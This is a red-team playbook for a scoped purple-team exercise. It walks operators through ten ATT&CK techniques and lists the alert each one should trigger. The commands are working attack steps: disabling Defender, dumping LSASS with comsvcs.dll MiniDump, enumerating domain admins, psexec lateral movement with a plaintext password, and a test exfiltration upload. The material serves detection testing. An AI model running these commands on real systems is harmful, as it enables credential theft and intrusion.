# Red-Team Playbook
**For:** Red-team operators (max 2 people) during PT-2026-007  
**Operator box:** isolated Linux VM with Caldera, Sliver, and the canary tooling.  
**Hard rule:** the operator box is the only host running offensive tooling. Endpoints in scope are targets, not the operator platform.

## Pre-exercise (T-30 min)

```bash
# On the operator box
bash /opt/purple-team/scripts/install_operator.sh  # one-time setup
bash /opt/purple-team/scripts/start_caldera.sh
bash /opt/purple-team/sliver/listener_setup.sh    # sets up the C2 listener
# Verify Caldera is up
curl -s http://127.0.0.1:8888 | head -5
```

## The 10-TTP sequence

Each TTP below is a Caldera operation. Run them in order. Do not skip ahead — the chain depends on the previous step having established its persistence.

### TTP 1: T1566.001 (Spear-phishing)
- Send the test phish from the operator box to the IR team's pre-arranged test mailbox.
- Document: target mailbox, attachment hash, send time, gateway verdict.
- Expected alert: Email gateway block on `exercise-phish.docm`.

### TTP 2: T1059.001 (PowerShell from Word)
- Operator opens the test phish on `ENG-WS01` (the IR team has pre-authorized this).
- Word spawns PowerShell with the canary marker in the command line: `-Command "Write-Host 'PurpleTeam-Canary-Exercise/1.0'"`.
- Expected alert: EDR PowerShell alert, Splunk 4104.

### TTP 3: T1547.001 (Run-key persistence)
- The PowerShell from TTP 2 writes the canary reg key: `HKLM\SOFTWARE\PurpleTeam\Canary`.
- Document: reg key path, value, write time.

### TTP 4: T1053.005 (Scheduled task)
- `schtasks /create /tn PurpleTeam-Exercise-Task /tr C:\PurpleTeam\agent.exe /sc daily`
- Expected alert: EDR scheduled task event.

### TTP 5: T1562.001 (Disable Defender)
- `Set-MpPreference -DisableRealtimeMonitoring $true` + canary reg write.
- Expected alert: EDR tamper protection.

### TTP 6: T1003.001 (LSASS dump)
- `rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\PurpleTeam\loot\lsass.bin full`
- **Critical:** have the IR team in the room for this one. T1003 is the highest-fidelity detection in the exercise. If they don't fire on this in 60 seconds, your EDR is broken.

### TTP 7: T1087.002 / T1069.002 (AD enumeration)
- `net user /domain` and `net group "Domain Admins" /domain`
- Expected alert: command-line logging.

### TTP 8: T1021.002 (Lateral movement)
- From `ENG-WS01`, `psexec \\ENG-WS02 -u CORP\operator -p CanaryPass! cmd.exe`
- Expected alert: Splunk 4624 type 3 correlation.

### TTP 9: T1567.002 (Exfil)
- Upload a 1KB test file (`purple-team-canary-testfile.txt`) to `purple-team-canary-2026.s3.amazonaws.com`.
- Expected alert: EDR network telemetry + canary domain match.

### TTP 10: T1113 (Screen capture — the canary TTP)
- Run `python3 /opt/purple-team/scripts/purple_canary_screencap.py --output C:\PurpleTeam\canary-screen-capture.png`
- The script writes a 1×1 PNG with metadata `PurpleTeam-Canary-File: true`.
- Expected alert: EDR file-write to canary path + Sigma rule `purple_team_canary_file_write`.

## Post-TTP documentation

After each TTP, append to `evidence/operator_log.md`:
```
2026-07-15 14:32:11 UTC | T1547.001 | ENG-WS01 | operator-1 | HKLM\SOFTWARE\PurpleTeam\Canary written
```

## Stop conditions for the operator

- IR lead says "pause" — kill all agents, run kill switch, log stop time.
- Stop-word `PURPLE-TEAM-ABORT` seen in Slack — same as above.
- You accidentally hit an out-of-scope endpoint — stop, notify both leads, run kill switch, do not restart until cleared.
- The canary S3 bucket contains real production data — stop, do not touch the data, escalate to CISO.

## Operator log location

`evidence/operator_log.md` on the operator box. Sync to the shared evidence bucket (`s3://purple-team-evidence-2026/operator_log/`) every 30 minutes. At end of exercise, the SHA256 of the final log is added to `evidence/SHA256SUMS.txt`.
